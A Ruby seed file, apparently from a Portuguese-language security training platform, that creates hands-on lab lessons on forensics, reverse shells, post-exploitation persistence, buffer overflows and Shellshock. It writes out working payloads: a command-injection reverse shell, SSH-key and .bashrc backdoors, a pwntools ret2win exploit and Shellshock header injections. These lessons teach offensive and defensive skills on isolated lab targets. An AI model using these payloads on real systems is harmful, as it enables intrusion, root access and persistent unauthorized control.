    é que a análise começa.

    ## Extraindo a credencial da captura de rede

    A `captura.pcap` guarda o tráfego do incidente. Protocolos antigos como o FTP enviam
    usuário e senha em texto claro, basta ler os pacotes:

    ```bash
    tshark -r ~/evidencias/captura.pcap -Y ftp.request -T fields -e ftp.request.command -e ftp.request.arg
    ```

    Procure as linhas `USER` e `PASS`. Para ver a conversa inteira, use
    `tshark -r ~/evidencias/captura.pcap -z follow,tcp,ascii,0 -q`.

    ## Lendo os metadados da imagem

    A foto recuperada carrega metadados EXIF que podem identificar o autor, a câmera e a
    data:

    ```bash
    exiftool ~/evidencias/foto_suspeito.jpg
    ```

    Repare no `Artist` e no `User Comment`. Nem tudo está nos metadados, porém. Dados
    podem ter sido anexados após o fim do JPEG, invisíveis no visualizador mas não para o
    `strings` nem para o `binwalk`:

    ```bash
    strings ~/evidencias/foto_suspeito.jpg | tail
    binwalk ~/evidencias/foto_suspeito.jpg
    ```

    ## Identificando o arquivo suspeito

    A extensão de um arquivo não prova nada, o que vale é o conteúdo. O `file` lê os
    magic bytes e revela o tipo real:

    ```bash
    file ~/evidencias/dump.bin
    ```

    É um banco SQLite. Abra e consulte as tabelas:

    ```bash
    sqlite3 ~/evidencias/dump.bin
    .tables
    SELECT * FROM funcionarios;
    SELECT * FROM acessos;
    ```

    ## Juntando as pistas

    Agora cruze as evidências: o nome no EXIF da foto corresponde a um usuário na tabela
    `funcionarios`, esse mesmo usuário aparece no login FTP da captura e na tabela
    `acessos` registrando o download em massa dos dados. Três fontes independentes
    apontam para o mesmo responsável, e a cadeia de custódia garante que nada disso foi
    adulterado durante a sua análise.

    ## Boas práticas

    Trabalhe sempre sobre cópias, nunca sobre a evidência original, documente cada
    comando e cada hash, e mantenha um registro cronológico do manuseio. É essa
    disciplina que faz a prova técnica se sustentar fora do laboratório.
  FORENSE

  forense_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(forense_body))
  LessonVersion.create!(
    lesson: forense_lesson,
    content_raw: forense_body,
    content_html: forense_html,
    checksum: Digest::SHA256.hexdigest(forense_body),
    git_sha: "seed-forense-evidencias-v1",
    front_matter: forense_lab_extras,
    status: :published
  )
end

# --- Lab real de shells reversos e bind shells na aula shells-reversos ---
# Liga o LabTemplate "Shells Reversos e Bind Shells" (atacante com terminal real + alvo
# vulneravel a command injection) a aula. Modelo com atacante (terminal_box=attacker): o
# aluno fica na caixa atacante, que tem netcat, e o alvo conecta de volta (shell reverso)
# ou abre uma porta para o aluno conectar (bind shell). A aula nasce em seeds.rb (array do
# mod_infra) e ganha conteudo via content_gaps.rb, por isso aqui so mesclamos as chaves do
# lab no front_matter da versao publicada atual. Se faltar versao (gap em prod), publica
# uma minima ja com o lab. O find_or_create_by! garante a aula num db:seed limpo.
shells_lab_extras = {
  "lab" => true,
  "objectives" => [
    "Reconhecer onde a entrada do usuário entra num comando de shell e por que isso é command injection",
    "Diferenciar shell reverso de bind shell e escolher o reverso quando o alvo conecta de volta",
    "Montar um listener com netcat e receber uma sessão interativa de um alvo comprometido",
    "Escolher um payload de shell reverso compatível com o que existe no alvo, aqui o python3"
  ],
  "checklist" => [
    "Abrir a aba Lab e iniciar o ambiente",
    "No terminal do atacante, descobrir sua rede e o seu IP com ip -o addr",
    "Achar o painel de diagnóstico do alvo na porta 9000 e confirmar a injeção com host=127.0.0.1;id",
    "Subir um listener na caixa atacante com nc -lvnp 4444",
    "Injetar o payload de shell reverso python3 apontando para o seu IP e a porta 4444",
    "Confirmar o shell recebido no listener e ler o objetivo em /opt/flag.txt"
  ],
  "hints" => [
    "O alvo está na mesma /24 do seu atacante. Veja seu IP com ip -o addr e abra o painel na porta 9000: curl http://ALVO:9000/ aponta para /diagnostico?host=...",
    "O parâmetro host vai parar dentro de um comando de shell sem nenhum filtro. Teste a injeção acrescentando um comando: curl \"http://ALVO:9000/diagnostico?host=127.0.0.1;id\" e veja a saída do id.",
    "Confirmada a execução, prepare o lado que escuta. Num shell do atacante suba o listener: nc -lvnp 4444. Deixe essa janela aberta e descubra o seu IP com ip -o addr.",
    "Falta o alvo conectar de volta. O alvo tem python3, então use o reverse shell python da cheatsheet apontando para o SEU IP e a porta 4444. Ele precisa ir URL-encodado no parâmetro host, por isso use curl -G com --data-urlencode.",
    "Payload exato (troque SEU_IP pelo IP do seu atacante): curl -G \"http://ALVO:9000/diagnostico\" --data-urlencode 'host=127.0.0.1; python3 -c \"import socket,os,pty;s=socket.socket();s.connect((\\\"SEU_IP\\\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\\\"/bin/sh\\\")\"' . Volte ao listener, você tem shell no alvo: rode id e cat /opt/flag.txt. Para um bind shell, injete python3 abrindo um listen no alvo e conecte com nc -nv ALVO PORTA."
  ],
  "resources" => [
    { "title" => "PayloadsAllTheThings - Reverse Shell Cheatsheet", "url" => "https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md" },
    { "title" => "GTFOBins", "url" => "https://gtfobins.github.io/" },
    { "title" => "netcat (nc) manual page", "url" => "https://man.openbsd.org/nc.1" }
  ]
}

shells_lesson = Lesson.find_or_create_by!(course_module: mod_infra, slug: "shells-reversos") do |l|
  l.title = "Shells Reversos e Bind Shells"
  l.access_level = :essential
  l.duration_minutes = 45
  l.xp = 90
  l.status = :published
end

shells_lesson.update!(lab_type: "Shells Reversos e Bind Shells")
shells_version = shells_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

if shells_version
  shells_fm = shells_version.front_matter || {}
  shells_version.update!(front_matter: shells_fm.merge(shells_lab_extras)) unless shells_fm["lab"] == true
else
  shells_body = <<~SHELLS
    # Shells Reversos e Bind Shells

    Conseguir executar um comando num alvo autorizado raramente é o objetivo final, é o
    começo. O próximo passo quase sempre é transformar essa execução pontual numa sessão
    interativa, um shell que aceite seus comandos como se você estivesse na frente da
    máquina. Neste lab você está na caixa atacante, que tem o netcat, e o alvo roda um
    painel de diagnóstico HTTP vulnerável a command injection. Você vai confirmar a
    injeção e usá-la para receber um shell, primeiro reverso e depois, como alternativa,
    um bind shell.

    Abra a aba **Lab**, inicie o ambiente e espere o terminal do atacante conectar.

    ## Reverso ou bind, quem conecta em quem

    No **shell reverso** o alvo conecta de volta para você, que fica escutando. No
    **bind shell** o alvo abre uma porta e espera você conectar nela. O reverso é o
    padrão porque a maioria das redes libera tráfego de saída com folga, enquanto conexões
    de entrada arbitrárias costumam esbarrar em firewall. Aqui, como atacante e alvo estão
    na mesma rede isolada, os dois modelos funcionam.

    ## Encontrando e confirmando a injeção

    Descubra o seu IP e o alvo na mesma sub-rede:

    ```bash
    ip -o addr
    ```

    O alvo serve um painel na porta alta `9000`. Veja a página inicial e o endpoint de
    diagnóstico:

    ```bash
    curl http://10.13.0.10:9000/
    curl "http://10.13.0.10:9000/diagnostico?host=127.0.0.1"
    ```

    O parâmetro `host` é concatenado direto num comando de shell no alvo, sem filtro.
    Confirme a injeção acrescentando um segundo comando com `;`:

    ```bash
    curl "http://10.13.0.10:9000/diagnostico?host=127.0.0.1;id"
    ```

    Se a resposta trouxer a saída do `id`, você tem execução de comando no alvo.

    ## Recebendo um shell reverso

    Primeiro suba o listener na sua caixa, numa janela separada:

    ```bash
    nc -lvnp 4444
    ```

    Agora faça o alvo conectar de volta. O alvo tem `python3`, então use o reverse shell
    python da Reverse Shell Cheatsheet apontando para o SEU IP e a porta `4444`. Como o
    payload tem espaços e aspas, mande-o URL-encodado com `curl -G --data-urlencode`:

    ```bash
    curl -G "http://10.13.0.10:9000/diagnostico" --data-urlencode 'host=127.0.0.1; python3 -c "import socket,os,pty;s=socket.socket();s.connect((\\"SEU_IP\\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\\"/bin/sh\\")"'
    ```

    Troque `SEU_IP` pelo endereço do seu atacante. Volte à janela do listener: a conexão
    chegou e você tem um shell no alvo. Leia o objetivo:

    ```bash
    id
    cat /opt/flag.txt
    ```

    ## A alternativa, um bind shell

    No bind shell quem escuta é o alvo. Injete um `python3` que abre um listen numa porta
    alta do alvo e depois conecte nele a partir do atacante:

    ```bash
    nc -nv 10.13.0.10 5555
    ```

    O mesmo resultado, caminho inverso: aqui foi o alvo quem abriu a porta e você quem
    conectou.

    ## Como se defende

    A causa raiz é concatenar entrada do usuário numa linha de comando de shell. O conserto
    é nunca montar comandos por string, usar APIs que passam argumentos como lista sem
    shell, validar a entrada com allowlist e aplicar o menor privilégio ao processo, para
    que um shell obtido não vire o controle da máquina inteira.
  SHELLS

  shells_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(shells_body))
  LessonVersion.create!(
    lesson: shells_lesson,
    content_raw: shells_body,
    content_html: shells_html,
    checksum: Digest::SHA256.hexdigest(shells_body),
    git_sha: "seed-shells-reversos-v1",
    front_matter: shells_lab_extras,
    status: :published
  )
end

# Liga o LabTemplate "Pós-Exploração e Persistência" a aula. Lab de pos-exploracao: o
# terminal abre DENTRO do alvo como student (terminal_box=target, shell_user=student) e
# NAO e preciso escalar privilegio (allow_privilege_escalation=false), o aluno ja chega
# com shell. A aula nasce em roadmap_trilhas.rb, por isso o find_or_create_by! garante
# que ela exista num db:seed limpo de producao.
posexp_lab_extras = {
  "lab" => true,
  "objectives" => [
    "Entender que ganhar um shell é o começo do trabalho, não o fim, e o que é pós-exploração",
    "Coletar informação local em um host comprometido (usuários, histórico e arquivos de configuração)",
    "Reconhecer credenciais plantadas e usá-las para abrir um recurso protegido",
    "Diferenciar os principais mecanismos de persistência e estabelecer dois deles de forma observável"
  ],
  "checklist" => [
    "Abrir a aba Lab e iniciar o ambiente",
    "No terminal, confirmar sua identidade com id e ler as pistas em ~/NOTAS.txt e ~/.bash_history",
    "Enumerar os usuários do host e localizar o arquivo de configuração em /var/backups",
    "Extrair a passphrase de backup do /var/backups/deploy.conf",
    "Abrir o cofre cifrado com openssl e ler a flag em /var/backups/cofre-prod.enc",
    "Estabelecer persistência (chave SSH e backdoor no .bashrc) e validar com checar-persistencia"
  ],
  "hints" => [
    "Você entrou como student num host já comprometido. Comece se situando: id, whoami e ls -la. Há uma nota do admin em ~/NOTAS.txt e comandos antigos em ~/.bash_history.",
    "O histórico mostra o admin mexendo no /var/backups. Enumere os usuários locais com grep -v nologin /etc/passwd e liste o diretório com ls -la /var/backups, há um config de deploy e um arquivo .enc.",
    "O arquivo /var/backups/deploy.conf guarda credenciais que não deviam estar ali. Leia-o com cat /var/backups/deploy.conf e repare na linha BACKUP_PASSPHRASE, é a chave do cofre cifrado.",
    "O cofre foi cifrado com openssl. Abra-o com a passphrase encontrada: openssl enc -d -aes-256-cbc -pbkdf2 -in /var/backups/cofre-prod.enc -pass pass:A_PASSPHRASE_DO_CONFIG. A flag EFFRONT{...} aparece aí.",
    "Agora garanta a persistência. Chave SSH: mkdir -p ~/.ssh && chmod 700 ~/.ssh; ssh-keygen -t ed25519 -N '' -f ~/.ssh/persist -q; cat ~/.ssh/persist.pub >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys. Backdoor de login: echo '(/usr/bin/id > /tmp/.beacon 2>&1 &)' >> ~/.bashrc. Valide com checar-persistencia."
  ],
  "resources" => [
    { "title" => "MITRE ATT&CK - Persistence (TA0003)", "url" => "https://attack.mitre.org/tactics/TA0003/" },
    { "title" => "MITRE ATT&CK - SSH Authorized Keys (T1098.004)", "url" => "https://attack.mitre.org/techniques/T1098/004/" },
    { "title" => "MITRE ATT&CK - Unix Shell Configuration Modification (T1546.004)", "url" => "https://attack.mitre.org/techniques/T1546/004/" },
    { "title" => "HackTricks - Linux Privilege Escalation e pós-exploração", "url" => "https://book.hacktricks.xyz/linux-hardening/privilege-escalation" }
  ]
}

posexp_lesson = Lesson.find_or_create_by!(course_module: mod_post, slug: "pos-exploracao-persistencia") do |l|
  l.title = "Pós-Exploração e Persistência"
  l.access_level = :essential
  l.duration_minutes = 45
  l.xp = 80
  l.status = :published
end

posexp_lesson.update!(lab_type: "Pós-Exploração e Persistência")
posexp_version = posexp_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

if posexp_version
  posexp_fm = posexp_version.front_matter || {}
  posexp_version.update!(front_matter: posexp_fm.merge(posexp_lab_extras)) unless posexp_fm["lab"] == true
else
  posexp_body = <<~POSEXP
    # Pós-Exploração e Persistência

    Conquistar um shell em um alvo é o começo do trabalho e não o fim, porque o acesso
    inicial costuma ser frágil, limitado e temporário, e o próximo passo é entender o
    host, coletar o que for útil e garantir que você consiga voltar mesmo que a porta de
    entrada original seja fechada.

    Nesta aula você entra em um host Linux já comprometido como o usuário comum `student`,
    sem precisar escalar privilégio, e a missão é puramente de pós-exploração, coletar
    informação local, abrir um cofre de backup cifrado com a credencial encontrada e
    estabelecer persistência de forma observável.

    O terminal real embutido já abre dentro do próprio alvo, como `student`, então abra a
    aba **Lab**, inicie o ambiente e aguarde o terminal conectar.

    ## Reconhecendo o terreno

    Antes de agir, descubra quem você é, onde está e o que o usuário anterior andou fazendo:

    ```bash
    id
    whoami
    ls -la
    cat ~/NOTAS.txt
    cat ~/.bash_history
    ```

    A nota deixada pelo admin e o histórico de comandos são as suas primeiras pistas, e os
    dois apontam para o diretório `/var/backups`.

    ## Coleta de informação local

    A coleta de informação local, também chamada de looting, é o trabalho de vasculhar o
    host atrás de credenciais, chaves, arquivos de configuração e qualquer dado que amplie
    o seu acesso, e aqui os alvos mais ricos são o `/etc/passwd`, o histórico de comandos
    e os arquivos sob `/var/backups`:

    ```bash
    grep -v nologin /etc/passwd
    ls -la /var/backups
    cat /var/backups/deploy.conf
    ```

    O arquivo `/var/backups/deploy.conf` guarda credenciais que nunca deveriam ter ficado
    ali, incluindo a linha `BACKUP_PASSPHRASE`, que é a passphrase usada para cifrar o
    cofre de backup.

    ## Abrindo o cofre e lendo a flag

    O cofre `/var/backups/cofre-prod.enc` foi cifrado com `openssl` no modo `aes-256-cbc`
    com `-pbkdf2`, é legível por você mas inútil sem a passphrase, então abra-o com a
    credencial encontrada no passo anterior:

    ```bash
    openssl enc -d -aes-256-cbc -pbkdf2 -in /var/backups/cofre-prod.enc -pass pass:A_PASSPHRASE_DO_CONFIG
    ```

    A flag `EFFRONT{...}` aparece em texto claro, provando que você juntou as pistas do
    looting até o segredo final.

    ## Estabelecendo persistência

    Persistência é garantir acesso continuado ao host mesmo depois de um reboot, de uma
    troca de senha ou do fechamento do vetor original, e você vai aplicar dois mecanismos
    clássicos e observáveis, ambos sob o controle do próprio usuário `student`.

    O primeiro é plantar a sua chave pública em `~/.ssh/authorized_keys`, o que permite
    entrar por SSH como `student` sem senha, técnica mapeada no MITRE ATT&CK como T1098.004:

    ```bash
    mkdir -p ~/.ssh && chmod 700 ~/.ssh
    ssh-keygen -t ed25519 -N '' -f ~/.ssh/persist -q
    cat ~/.ssh/persist.pub >> ~/.ssh/authorized_keys
    chmod 600 ~/.ssh/authorized_keys
    ```

    O segundo é modificar o arquivo de inicialização do shell `~/.bashrc` para rodar um
    código seu a cada login interativo, técnica mapeada no MITRE ATT&CK como T1546.004:

    ```bash
    echo '(/usr/bin/id > /tmp/.beacon 2>&1 &)' >> ~/.bashrc
    ```

    Valide os dois mecanismos com o verificador que acompanha o lab, que confere a chave e
    o backdoor e confirma a persistência:

    ```bash
    checar-persistencia
    ```

    ## Como se defende

    A defesa passa por não deixar credenciais em arquivos de configuração e históricos,
    por monitorar escritas em `~/.ssh/authorized_keys` e em arquivos de inicialização de
    shell, por restringir o login por chave a usuários previstos e por auditar
    periodicamente contas, cron e serviços em busca de pontos de persistência plantados.
  POSEXP

  posexp_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(posexp_body))
  LessonVersion.create!(
    lesson: posexp_lesson,
    content_raw: posexp_body,
    content_html: posexp_html,
    checksum: Digest::SHA256.hexdigest(posexp_body),
    git_sha: "seed-pos-exploracao-v1",
    front_matter: posexp_lab_extras,
    status: :published
  )
end

# Liga o LabTemplate "Buffer Overflow e Exploração Binária" a aula. Lab de exploracao: o
# terminal abre DENTRO do alvo como student (terminal_box=target, shell_user=student) e o
# orquestrador sobe o alvo sem no-new-privileges (allow_privilege_escalation), pois o
# binario vulneravel e SUID root e a leitura da flag precisa de root. A aula pertence ao
# modulo de exploracao de infraestrutura (mod_infra) e o find_or_create_by! garante que
# ela exista num db:seed limpo de producao.
bof_lab_extras = {
  "lab" => true,
  "objectives" => [
    "Entender o layout da pilha: buffer, RBP salvo e endereço de retorno, e por que o estouro o alcança",
    "Reconhecer as proteções de binário (canary, NX, PIE, ASLR) e por que o ret2win funciona mesmo com ASLR ligado",
    "Encontrar o offset até o endereço de retorno usando um padrão cíclico",
    "Redirecionar a execução para a função win() (ret2win) e, por ser SUID root, ler um arquivo protegido"
  ],
  "checklist" => [
    "Abrir a aba Lab e iniciar o ambiente",
    "Reconhecer o binário com file e checksec: confirmar 64-bit, SUID root, sem canary e sem PIE",
    "Desmontar o binário com objdump para localizar as funções vuln() e win()",
    "Descobrir o offset do buffer até o endereço de retorno com um padrão cíclico (cyclic/pattern)",
    "Obter o endereço fixo de win() com objdump ou readelf (no-PIE, imune a ASLR)",
    "Montar o payload com pwntools e sobrescrever o RET com o endereço de win(), virando root e lendo /root/flag.txt"
  ],
  "hints" => [
    "Você entrou como student, sem privilégio. O binário vulnerável é /opt/challenge/vuln (SUID root) e o código-fonte está em ~/vuln.c. Comece reconhecendo o alvo: file /opt/challenge/vuln e checksec /opt/challenge/vuln, repare que não há canary e não há PIE.",
    "Para achar o offset, gere um padrão cíclico e veja onde ele sobrescreve o endereço de retorno. Em pwntools: cyclic 200 como entrada, rode o binário sob gdb, deixe quebrar e use cyclic_find no valor que caiu no RIP. O buffer tem 64 bytes e logo após vem o RBP salvo (8 bytes), então o offset até o RET é 72.",
    "O endereço de win() é fixo porque o binário é no-PIE (imune a ASLR). Descubra com objdump -d /opt/challenge/vuln | grep '<win>:' ou readelf -s /opt/challenge/vuln | grep win, ou direto no pwntools com ELF('/opt/challenge/vuln').symbols['win'].",
    "Monte o payload com pwntools: encha o buffer até o RET e coloque o endereço de win() logo depois. payload = b'A' * 72 + p64(elf.symbols['win']). Não precisa de endereço de pilha, por isso o ASLR não atrapalha.",
    "Exploit completo: python3 -c \"from pwn import *; e=ELF('/opt/challenge/vuln'); io=process(e.path); io.recvuntil(b'senha: '); io.sendline(b'A'*72 + p64(e.symbols['win'])); io.interactive()\". A função win() faz setuid(0), imprime a flag de /root/flag.txt e abre um shell root."
  ],
  "resources" => [
    { "title" => "Smashing The Stack For Fun And Profit (Aleph One, Phrack 49)", "url" => "http://phrack.org/issues/49/14.html" },
    { "title" => "Nightmare - Introduction to Binary Exploitation (guyinatuxedo)", "url" => "https://guyinatuxedo.github.io/" },
    { "title" => "pwn.college - Program Security e Memory Errors", "url" => "https://pwn.college/" },
    { "title" => "pwntools - documentação", "url" => "https://docs.pwntools.com/en/stable/" }
  ]
}

bof_lesson = Lesson.find_or_create_by!(course_module: mod_infra, slug: "buffer-overflow-binaria") do |l|
  l.title = "Buffer Overflow e Exploração Binária"
  l.access_level = :complete
  l.duration_minutes = 75
  l.xp = 120
  l.status = :published
end

bof_lesson.update!(lab_type: "Buffer Overflow e Exploração Binária")
bof_version = bof_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

if bof_version
  bof_fm = bof_version.front_matter || {}
  bof_version.update!(front_matter: bof_fm.merge(bof_lab_extras)) unless bof_fm["lab"] == true
else
  bof_body = <<~BOF
    # Buffer Overflow e Exploração Binária

    O buffer overflow de pilha é a falha de memória mais clássica da exploração binária,
    quando um programa copia mais dados do que cabem em um buffer, o excesso transborda
    sobre o que está guardado logo adiante na pilha, incluindo o endereço de retorno
    salvo da função. Quem controla esse endereço controla para onde a execução vai quando
    a função termina. Nesta aula você entra em um alvo Linux como o usuário comum
    `student` e explora um binário SUID root vulnerável, desviando a execução para uma
    função escondida e lendo a flag protegida, uma técnica chamada ret2win.

    O terminal real embutido já abre dentro do próprio alvo, como `student`, com `gcc`,
    `gdb`, `objdump`, `readelf` e `pwntools` instalados. Abra a aba **Lab**, inicie o
    ambiente e espere o terminal conectar.

    ## Reconhecendo o terreno

    Antes de qualquer coisa, saiba quem você é e inspecione o alvo. O binário vulnerável
    é `/opt/challenge/vuln` e o código-fonte ficou em `~/vuln.c` como material de estudo:

    ```bash
    id
    cat ~/NOTAS.txt
    file /opt/challenge/vuln
    checksec /opt/challenge/vuln
    ```

    O `file` confirma um ELF 64-bit SUID root, e o `checksec` mostra as proteções: sem
    canary de pilha (nada vigia o endereço de retorno), sem PIE (o binário carrega sempre
    no mesmo endereço) e NX ativado (a pilha não é executável, por isso não vamos injetar
    shellcode, vamos reusar código que já existe).

    ## Por que o ret2win vence o ASLR

    O ASLR randomiza os endereços de bibliotecas e da pilha a cada execução, mas quando o
    binário é compilado sem PIE o seu próprio código fica num endereço fixo, o mesmo em
    toda execução. A função `win()` do binário tem endereço fixo, então basta desviar o
    retorno para ela, sem depender de nenhum endereço de pilha ou de libc. É por isso que
    o ret2win funciona mesmo com o ASLR ligado no host.

    ## Achando o offset até o endereço de retorno

    A função `vuln()` lê a entrada para um buffer pequeno sem limitar o tamanho. Para
    saber quantos bytes separam o início do buffer do endereço de retorno salvo, use um
    padrão cíclico, que nunca repete uma sequência, assim o valor que acabar no RIP revela
    o offset exato:

    ```bash
    python3 -c "from pwn import *; print(cyclic(200).decode())"
    ```

    Rode o binário sob o `gdb`, mande esse padrão como entrada, deixe o programa quebrar
    ao retornar e veja qual trecho do padrão caiu no RIP, depois converta com
    `cyclic_find`. Aqui o buffer tem 64 bytes e logo após vem o RBP salvo de 8 bytes, logo
    o offset até o endereço de retorno é **72**.

    ## Descobrindo o endereço de win()

    Como o binário é no-PIE, o endereço de `win()` é fixo e fácil de obter:

    ```bash
    objdump -d /opt/challenge/vuln | grep '<win>:'
    readelf -s /opt/challenge/vuln | grep win
    ```

    ## Montando o payload com pwntools

    O payload enche o buffer até o endereço de retorno e coloca o endereço de `win()` logo
    depois. A `read()` do alvo lê bytes crus, então os zeros do endereço não atrapalham:

    ```python
    from pwn import *

    elf = ELF("/opt/challenge/vuln")
    payload = b"A" * 72 + p64(elf.symbols["win"])

    io = process(elf.path)
    io.recvuntil(b"senha: ")
    io.sendline(payload)
    io.interactive()
    ```

    Quando `vuln()` retorna, em vez de voltar para `main()` a execução cai em `win()`.
    Como o binário é SUID root, `win()` faz `setuid(0)`, lê `/root/flag.txt` e abre um
    shell de root. Leia a flag `EFFRONT{...}` e confirme o privilégio com `id`.

    ## Como se defende

    A defesa em camadas é o que torna esse ataque inviável na prática: o canary de pilha
    (`-fstack-protector`) detecta a sobrescrita do endereço de retorno e aborta, o PIE com
    ASLR randomiza o endereço do próprio binário, o NX impede executar a pilha, e funções
    de leitura com limite (`fgets`, `read` com tamanho correto) evitam o estouro na
    origem. Remover o bit SUID de binários que não precisam dele reduz o impacto quando
    algo ainda assim falha.
  BOF

  bof_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(bof_body))
  LessonVersion.create!(
    lesson: bof_lesson,
    content_raw: bof_body,
    content_html: bof_html,
    checksum: Digest::SHA256.hexdigest(bof_body),
    git_sha: "seed-buffer-overflow-v1",
    front_matter: bof_lab_extras,
    status: :published
  )
end

# Liga o LabTemplate "CVE Exploits e Exploit Development" (atacante com terminal real + alvo
# Shellshock) a aula cve-exploits-development do modulo de exploracao de infraestrutura
# (mod_infra). O find_or_create_by! garante a aula num db:seed limpo de producao e so mescla
# as chaves do lab no front_matter da versao publicada atual; se faltar versao, publica uma
# minima ja com o lab. Lab mais dificil da trilha, modelo de atacante como o shells-reversos.
cve_lab_extras = {
  "lab" => true,
  "objectives" => [
    "Mapear de serviço e versão para o CVE correspondente, aqui o Shellshock (CVE-2014-6271)",
    "Entender por que um cabeçalho HTTP vira variável de ambiente no CGI e como o bash vulnerável a executa",
    "Explorar o Shellshock manualmente com curl para obter execução remota de comando no alvo",
    "Pegar um PoC público quebrado e consertá-lo até funcionar, a habilidade central do exploit development"
  ],
  "checklist" => [
    "Abrir a aba Lab, iniciar o ambiente e, no atacante, achar o alvo na sua /24 com ip -o addr e nmap",
    "Identificar o serviço e a versão com nmap -sV e ver no HTML da página inicial o endpoint CGI /cgi-bin/status.sh",
    "Mapear o CVE: um CGI sobre bash antigo aponta para o Shellshock (CVE-2014-6271)",
    "Obter o PoC em ~/exploits/shellshock.py e consertar os FIXME (IP, porta, caminho do CGI e o prefixo de função do payload)",
    "Explorar: disparar o payload () { :;}; <comando> no cabeçalho User-Agent e obter RCE (confirme com id, deve sair uid=0 root)",
    "Ler a flag com o RCE em /var/www/flag, pelo curl manual e pelo PoC consertado"
  ],
  "hints" => [
    "O alvo está na mesma /24 do seu atacante. Descubra o IP com ip -o addr e a porta com nmap -sV ALVO, o serviço HTTP responde numa porta alta (8088). Abra a página inicial com curl http://ALVO:8088/ e repare no comentário e no link para o CGI.",
    "O HTML aponta para /cgi-bin/status.sh, um CGI legado. CGI interpretado por bash antigo é o sinal clássico do Shellshock (CVE-2014-6271). Teste o CGI normal primeiro: curl http://ALVO:8088/cgi-bin/status.sh, ele devolve o horário do servidor.",
    "No Shellshock, cada cabeçalho HTTP vira variável de ambiente no CGI, e o bash vulnerável executa um comando escondido numa definição de função. O formato do payload é () { :;}; seguido do comando. Confirme a execução com o id: curl -H 'User-Agent: () { :;}; echo; echo; /usr/bin/id' http://ALVO:8088/cgi-bin/status.sh, se sair uid=0(root) você tem RCE.",
    "Agora o exploit development: o PoC em ~/exploits/shellshock.py está quebrado de propósito. Abra com vi e conserte os quatro FIXME, o TARGET (IP real do alvo), o PORT (8088), o CGI_PATH (/cgi-bin/status.sh) e o payload, que precisa começar com o prefixo de função () { :;}; antes do comando. Rode com python3 -I ~/exploits/shellshock.py.",
    "Comandos exatos. Manual, lendo a flag: curl -H 'User-Agent: () { :;}; echo; echo; /bin/cat /var/www/flag' http://ALVO:8088/cgi-bin/status.sh . No PoC consertado: TARGET = \"IP_DO_ALVO\", PORT = 8088, CGI_PATH = \"/cgi-bin/status.sh\" e payload = \"() { :;}; echo; echo; \" + COMMAND (com COMMAND = \"/bin/cat /var/www/flag\"); rode python3 -I ~/exploits/shellshock.py e a flag EFFRONT{...} aparece na resposta."
  ],
  "resources" => [
    { "title" => "NVD - CVE-2014-6271 (Shellshock)", "url" => "https://nvd.nist.gov/vuln/detail/CVE-2014-6271" },
    { "title" => "Red Hat - Shellshock (Bash) advisory CVE-2014-6271", "url" => "https://access.redhat.com/security/cve/CVE-2014-6271" },
    { "title" => "Exploit-DB - GNU Bash Shellshock Environment Variable Command Injection", "url" => "https://www.exploit-db.com/exploits/34900" }
  ]
}

cve_lesson = Lesson.find_or_create_by!(course_module: mod_infra, slug: "cve-exploits-development") do |l|
  l.title = "CVE Exploits e Exploit Development"
  l.access_level = :complete
  l.duration_minutes = 90
  l.xp = 140
  l.status = :published
end

cve_lesson.update!(lab_type: "CVE Exploits e Exploit Development")
cve_version = cve_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

if cve_version
  cve_fm = cve_version.front_matter || {}
  cve_version.update!(front_matter: cve_fm.merge(cve_lab_extras)) unless cve_fm["lab"] == true
else
  cve_body = <<~CVE
    # CVE Exploits e Exploit Development

    Exploit development começa muito antes de escrever um exploit do zero. Na prática diária
    do pentest, o mais comum é partir de um PoC público, de um CVE conhecido, e adaptá-lo até
    ele funcionar contra o SEU alvo, com o IP certo, a porta certa, o caminho certo e o
    payload no formato exato que aquele serviço espera. Um PoC raramente roda de primeira,
    ele foi escrito para outro ambiente. Saber lê-lo, entender o que cada campo faz e
    consertá-lo é a habilidade que separa quem só roda ferramentas de quem explora de verdade.

    Neste lab, o mais difícil da trilha, você está na caixa atacante e o alvo roda um serviço
    HTTP com um CGI legado interpretado por um **bash 4.3 pré-patch**, vulnerável ao
    **Shellshock (CVE-2014-6271)**. Você vai mapear o serviço ao CVE, explorar manualmente com
    `curl` e, principalmente, consertar um PoC público quebrado de propósito até ler a flag.

    Abra a aba **Lab**, inicie o ambiente e espere o terminal do atacante conectar.

    ## O que é o Shellshock

    O Shellshock é uma falha no próprio bash. Ao iniciar, o bash importa do ambiente variáveis
    que definem funções, no formato `() { ...; }`. Nas versões afetadas, o parser não parava no
    fim da função, ele continuava e executava qualquer comando colocado logo depois do `}`.
    Quando um servidor web com CGI está no meio, isso vira execução remota de comando, porque o
    servidor transforma cada cabeçalho HTTP da requisição em variável de ambiente antes de
    rodar o CGI. Um cabeçalho como o `User-Agent` com o valor `() { :;}; comando` faz o bruto do
    bash executar `comando` no alvo.

    ## Reconhecimento e mapeamento do CVE

    Descubra o seu IP e o alvo na mesma sub-rede e identifique o serviço e a versão:

    ```bash
    ip -o addr
    nmap -sV ALVO
    ```

    O serviço HTTP está numa porta alta. Veja a página inicial, o HTML aponta para um CGI:

    ```bash
    curl http://ALVO:8088/
    curl http://ALVO:8088/cgi-bin/status.sh
    ```

    Um CGI interpretado por um bash antigo é a assinatura do Shellshock. Esse é o passo de
    mapear o serviço ao CVE, o CVE-2014-6271.

    ## Exploração manual com curl

    Injete o payload num cabeçalho e confirme a execução com o `id`:

    ```bash
    curl -H 'User-Agent: () { :;}; echo; echo; /usr/bin/id' http://ALVO:8088/cgi-bin/status.sh
    ```

    Se a resposta trouxer `uid=0(root)`, você tem RCE como root. Agora leia o objetivo:

    ```bash
    curl -H 'User-Agent: () { :;}; echo; echo; /bin/cat /var/www/flag' http://ALVO:8088/cgi-bin/status.sh
    ```

    ## Exploit development, consertando o PoC

